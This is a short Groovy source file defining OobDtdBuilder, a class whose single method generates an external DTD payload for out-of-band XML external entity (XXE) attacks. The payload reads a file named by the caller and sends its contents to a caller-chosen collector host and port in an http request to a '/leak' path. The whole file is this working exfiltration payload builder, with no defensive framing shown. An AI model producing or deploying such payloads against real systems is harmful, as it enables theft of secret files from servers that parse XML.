package org.example.ingest

import java.nio.charset.StandardCharsets

class OobDtdBuilder {

  static byte[] buildDtd(String secretPath, String collectorHost, int port) {
    def dtd = """<!ENTITY % file SYSTEM "${secretPath}">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://${collectorHost}:${port}/leak?x=%file;'>">
%eval;
%exfil;
"""
    return dtd.getBytes(StandardCharsets.UTF_8)
  }
}
